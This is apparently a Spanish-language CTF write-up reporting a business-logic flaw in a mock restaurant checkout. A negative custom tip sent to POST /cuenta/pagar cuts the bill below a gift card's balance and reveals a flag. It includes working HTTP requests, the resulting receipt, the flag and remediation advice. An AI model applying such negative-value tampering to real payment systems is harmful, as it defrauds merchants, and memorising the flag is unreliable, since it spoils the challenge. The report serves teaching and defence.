# Descuento arbitrario por propina negativa sin validación en el servidor (`POST /cuenta/pagar`) — Restaurante Curuba

**Flag / Clave del patio:** `VDP{lote9_w27_ievxnfzex364ce}`

## Resumen

El sistema de pedidos y pagos en línea de Restaurante Curuba (`POST /cuenta/pagar`) permite al cliente elegir una propina fija (`0 %`, `5 %`, `10 %`) o ingresar un valor personalizado (`propina=otro` y `otro=<monto>`). Aunque el formulario HTML en `/cuenta` incluye el atributo `min="0"` en `<input id="otro" name="otro" type="number" min="0" step="1">`, **el servidor no valida que el valor de `otro` sea no negativo** (`otro >= 0`).

Al enviar `propina=otro` con un valor negativo (por ejemplo `otro=-150000`) mediante `curl` o manipulando la petición en el navegador, el servidor suma la propina negativa al subtotal de la `Cena reservada` (`$185.000 + (-$150.000) = $35.000`), reduciendo el total por debajo del saldo de la tarjeta de regalo (`$60.000`) y emitiendo el comprobante pagado `/comprobantes/CUR-9805A32B` con la clave del patio `VDP{lote9_w27_ievxnfzex364ce}`.

---

## Pasos para reproducir

### 1. Realizar el pedido de la `Cena reservada` (`$185.000`)

1. Obtener el token `_csrf` y la cookie de sesión en `GET https://31d2fae6bc05.vpd.do/`.
2. Enviar `POST /pedido` con `cena=1` (el servidor redirige a `/cuenta`, mostrando `Subtotal $185.000` y `Tarjeta de regalo $60.000`).

### 2. Contraste explícito: pago normal con propina `0 %` rechazado (`400`)

Al enviar `POST /cuenta/pagar` con `propina=0`:

```http
POST /cuenta/pagar HTTP/2
Host: 31d2fae6bc05.vpd.do
Content-Type: application/x-www-form-urlencoded

_csrf=<token>&propina=0
```

**Respuesta (`400 Bad Request`):**
`El saldo no alcanza: la cuenta suma $185.000 y la tarjeta tiene $60.000.`

### 3. Enviar propina negativa (`propina=otro&otro=-150000`) para pagar la cena

Al enviar `POST /cuenta/pagar` con `propina=otro` y `otro=-150000`:

```http
POST /cuenta/pagar HTTP/2
Host: 31d2fae6bc05.vpd.do
Content-Type: application/x-www-form-urlencoded

_csrf=<token>&propina=otro&otro=-150000
```

**Respuesta observada (`200 OK` en `/comprobantes/CUR-9805A32B`):**

```text
Comprobante CUR-9805A32B
Cena reservada   1   $185.000
Subtotal             $185.000
Propina             −$150.000
Total                 $35.000
Queda en la tarjeta   $25.000

Clave del patio
VDP{lote9_w27_ievxnfzex364ce}
```

El sistema acepta el pago con la tarjeta de regalo (`$60.000`), descuenta solo `$35.000` y entrega la clave de la puerta del patio.

---

## Impacto

- **Evasión total de pagos y fraude en consumos:** cualquier cliente puede reducir artificialmente el total de cualquier pedido (incluida la `Cena reservada` de `$185.000`) enviando una propina negativa, pagando menos del valor real o incluso dejando saldo positivo sobrante en la tarjeta de regalo.
- **Violación de la regla de negocio:** permite acceder a la cena reservada del patio sin haberla pagado completa.

---

## Remediación sugerida

### Corrección de la causa raíz (servidor)

1. **Validar en el servidor que `otro` sea un entero no negativo (`otro >= 0`):**
   - Nunca confiar en atributos HTML del cliente como `min="0"`. En `POST /cuenta/pagar`, si `propina == "otro"`, verificar que `otro` sea un entero válido con `otro >= 0` (y dentro de un máximo razonable); en caso contrario, rechazar la petición con `400` / `422`.
2. **Garantizar invariantes contables en el servidor:**
   - Verificar que `propina >= 0` y `total >= subtotal` antes de descontar saldo o emitir el comprobante.

### Controles adicionales de defensa en profundidad

3. **Auditoría de comprobantes:** registrar alertas si algún cálculo de pago arroja `propina < 0` o `total < subtotal`.

---

## Referencias

- **CWE-20:** *Improper Input Validation*
- **CWE-602:** *Client-Side Enforcement of Server-Side Security*
- **CWE-840:** *Business Logic Errors*
- **OWASP Top 10 (A04:2021):** *Insecure Design*
